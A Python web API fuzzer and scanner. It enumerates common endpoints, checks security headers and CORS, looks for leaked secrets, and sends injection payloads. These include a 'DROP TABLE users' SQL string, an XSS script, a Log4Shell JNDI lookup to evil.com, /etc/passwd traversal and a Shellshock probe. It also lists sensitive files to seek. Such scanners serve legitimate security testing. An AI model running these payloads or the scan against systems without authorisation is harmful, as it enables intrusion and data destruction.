import requests
import re
import time
import logging
import concurrent.futures
from typing import Dict, List, Any
from datetime import datetime

# Logging setup
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Common endpoints for fuzzing
COMMON_ENDPOINTS = [
    # Admin and Management
    "admin", "dashboard", "manage", "console", "panel",
    # Authentication
    "login", "register", "auth", "oauth", "token", "logout",
    # API Versions
    "api", "v1", "v2", "v3", "beta", "test", "dev",
    # Configuration and Status
    "config", "settings", "setup", "status", "health", "metrics",
    # Debug and Development
    "debug", "swagger", "docs", "redoc",
    # Data Access
    "users", "accounts", "profiles", "data", "export",
    # System Operations
    "backup", "logs", "system", "monitor", "stats"
]

# Payloads for injection testing
INJECTION_PAYLOADS = [
    "' OR '1'='1", 
    "'; DROP TABLE users--",
    "<script>alert(1)</script>",
    "${jndi:ldap://evil.com/x}",
    "../../etc/passwd",
    "() { :; }; echo vulnerable"
]

# Security headers expected
SECURITY_HEADERS = {
    "X-XSS-Protection": ["0", "1", "1; mode=block"],
    "X-Frame-Options": ["DENY", "SAMEORIGIN"],
    "X-Content-Type-Options": ["nosniff"],
    "Strict-Transport-Security": ["max-age=31536000; includeSubDomains"],
    "Content-Security-Policy": ["default-src 'self'"]
}

# Sensitive files
SENSITIVE_FILES = [
    ".env", "config.json", "settings.json", "database.yml",
    "credentials.xml", "secrets.yaml", ".git/config",
    "wp-config.php", "web.config", "phpinfo.php"
]

# ------------------------------------------------------------------
# Utility: Safe HTTP requests
def make_request(url: str, method: str = "GET", data: Any = None, headers: Dict = None, timeout: int = 10) -> requests.Response:
    try:
        return requests.request(
            method,
            url,
            json=data if method in ["POST", "PUT", "PATCH"] else None,
            params=data if method == "GET" else None,
            headers=headers or {},
            timeout=timeout,
            verify=False  # Ignore SSL errors for fuzzing
        )
    except requests.exceptions.Timeout:
        logger.warning(f"Request timed out: {url}")
        raise
    except requests.exceptions.RequestException as e:
        logger.debug(f"Request failed: {url} | {str(e)}")
        raise

# ------------------------------------------------------------------
# Header Analysis
def analyze_response_headers(headers: Dict) -> Dict:
    analysis = {
        "missing_security_headers": [],
        "misconfigured_headers": [],
        "cors_config": None,
        "server_info_leaked": False
    }
    
    for header, values in SECURITY_HEADERS.items():
        if header not in headers:
            analysis["missing_security_headers"].append(header)
        elif headers[header] not in values:
            analysis["misconfigured_headers"].append({
                "header": header,
                "value": headers[header],
                "recommended": values
            })
    
    if "Access-Control-Allow-Origin" in headers:
        analysis["cors_config"] = {
            "allow_origin": headers["Access-Control-Allow-Origin"],
            "allow_methods": headers.get("Access-Control-Allow-Methods"),
            "allow_headers": headers.get("Access-Control-Allow-Headers")
        }
    
    if "Server" in headers or "X-Powered-By" in headers:
        analysis["server_info_leaked"] = True
    
    return analysis

# ------------------------------------------------------------------
# Injection Testing
def test_injection_vulnerabilities(url: str, method: str) -> List[Dict]:
    findings = []
    for payload in INJECTION_PAYLOADS:
        try:
            param_url = f"{url}{'&' if '?' in url else '?'}test={payload}"
            response = make_request(param_url, method)

            if any(err in response.text.lower() for err in [
                "error", "exception", "odbc", "sql", "database", 
                "stack trace", "syntax error", "/etc/passwd",
                "mysqli", "oracle", "postgresql"
            ]):
                findings.append({
                    "type": "Injection",
                    "payload": payload,
                    "location": "URL Parameter",
                    "evidence": "Error message in response",
                    "severity": "high"
                })

            # Header injection
            headers = {"User-Agent": payload, "Referer": payload}
            response = make_request(url, method, headers=headers)
            if response.status_code >= 500:
                findings.append({
                    "type": "Injection",
                    "payload": payload,
                    "location": "Headers",
                    "evidence": f"Server error {response.status_code}",
                    "severity": "medium"
                })

            # Body injection
            if method in ["POST", "PUT", "PATCH"]:
                data = {"test": payload}
                response = make_request(url, method, data=data)
                if response.status_code >= 500:
                    findings.append({
                        "type": "Injection",
                        "payload": payload,
                        "location": "Body",
                        "evidence": "Server error",
                        "severity": "high"
                    })
        except Exception:
            continue
    return findings

# ------------------------------------------------------------------
# Endpoint Testing
def test_endpoint(base_url: str, path: str, methods: List[str] = ["GET", "POST", "PUT", "DELETE"]) -> Dict:
    url = f"{base_url}/{path}"
    results = {
        "path": f"/{path}",
        "findings": [],
        "response_times": {},
        "headers": {},
        "methods_allowed": [],
        "security_analysis": {
            "header_analysis": None,
            "injection_tests": [],
            "auth_bypass": [],
            "sensitive_data_exposure": [],
            "misconfigurations": []
        }
    }

    for method in methods:
        try:
            start = time.time()
            response = make_request(url, method, timeout=3)
            elapsed = round(time.time() - start, 3)

            if response.status_code not in [404, 403]:
                results["findings"].append({
                    "method": method,
                    "status_code": response.status_code,
                    "content_type": response.headers.get("content-type", ""),
                    "content_length": len(response.content)
                })
                results["response_times"][method] = elapsed
                results["headers"][method] = dict(response.headers)
                results["methods_allowed"].append(method)

                # Header analysis
                results["security_analysis"]["header_analysis"] = analyze_response_headers(response.headers)

                # Injection tests
                if method in ["GET", "POST", "PUT"]:
                    results["security_analysis"]["injection_tests"].extend(
                        test_injection_vulnerabilities(url, method)
                    )

                # Sensitive data patterns
                sensitive_patterns = [
                    r"password[\"']?\s*:", r"api[_-]?key[\"']?\s*:", 
                    r"secret[\"']?\s*:", r"token[\"']?\s*:"
                ]
                for pattern in sensitive_patterns:
                    if re.search(pattern, response.text.lower()):
                        results["security_analysis"]["sensitive_data_exposure"].append({
                            "pattern": pattern,
                            "endpoint": path
                        })

                # Info disclosure
                if response.headers.get("Server") or response.headers.get("X-Powered-By"):
                    results["security_analysis"]["misconfigurations"].append({
                        "type": "Information Disclosure",
                        "detail": "Server headers exposed"
                    })

            if "access-control-allow-origin" in response.headers:
                results["cors"] = response.headers["access-control-allow-origin"]

        except Exception as e:
            logger.debug(f"{method} {url} failed: {e}")

    return results if results["findings"] else None

# ------------------------------------------------------------------
# Fuzzer Orchestration
def fuzz_endpoints(base_url: str) -> Dict:
    if base_url.endswith("/"):
        base_url = base_url[:-1]

    logger.info(f"[*] Fuzzing {base_url} with {len(COMMON_ENDPOINTS)} endpoints")

    results = {
        "discovered_endpoints": [],
        "statistics": {
            "tested": len(COMMON_ENDPOINTS),
            "discovered": 0,
            "by_status": {},
            "by_method": {},
            "avg_response_time": 0.0
        },
        "cors_findings": [],
        "potential_vulnerabilities": [],
        "performance": {}
    }

    start = time.time()
    response_times = []

    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
        futures = {executor.submit(test_endpoint, base_url, ep): ep for ep in COMMON_ENDPOINTS}
        for fut in concurrent.futures.as_completed(futures):
            ep_result = fut.result()
            if ep_result:
                results["discovered_endpoints"].append(ep_result)
                for f in ep_result["findings"]:
                    code = str(f["status_code"])
                    results["statistics"]["by_status"][code] = results["statistics"]["by_status"].get(code, 0) + 1
                    method = f["method"]
                    results["statistics"]["by_method"][method] = results["statistics"]["by_method"].get(method, 0) + 1
                    if method in ep_result["response_times"]:
                        response_times.append(ep_result["response_times"][method])
                    if code in ["200", "201"] and any(s in ep_result["path"].lower() for s in ["admin", "debug", "dev"]):
                        results["potential_vulnerabilities"].append({
                            "type": "Sensitive Endpoint",
                            "path": ep_result["path"],
                            "method": method,
                            "severity": "high"
                        })
                if "cors" in ep_result:
                    results["cors_findings"].append({
                        "path": ep_result["path"],
                        "policy": ep_result["cors"]
                    })

    results["statistics"]["discovered"] = len(results["discovered_endpoints"])
    if response_times:
        results["statistics"]["avg_response_time"] = sum(response_times) / len(response_times)

    total_time = round(time.time() - start, 2)
    results["performance"] = {
        "execution_time": total_time,
        "req_per_sec": round(len(COMMON_ENDPOINTS) / total_time, 2)
    }

    return results
